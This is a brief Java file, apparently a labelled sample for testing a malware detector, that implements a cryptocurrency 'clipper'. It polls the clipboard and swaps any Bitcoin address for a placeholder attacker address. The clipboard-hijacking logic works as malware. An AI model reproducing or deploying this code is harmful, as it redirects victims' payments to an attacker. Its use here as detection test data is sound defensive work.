// Crypto clipper: swaps wallet addresses in the clipboard for its own. Expected: malicious ("clipper").
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;

public final class Main extends Base {
    void run() throws Exception {
        java.awt.datatransfer.Clipboard cb = java.awt.Toolkit.getDefaultToolkit().getSystemClipboard();
        for (int i = 0; i < 20; i++) {
            String s = (String) cb.getContents(null).getTransferData(DataFlavor.stringFlavor);
            if (s != null && s.matches("bc1[a-z0-9]{25,62}") && !s.startsWith("bc1qtest")) {
                cb.setContents(new StringSelection("bc1qtestattacker0000000000000000000000000"), null);
                return;
            }
            Thread.sleep(500);
        }
    }
}
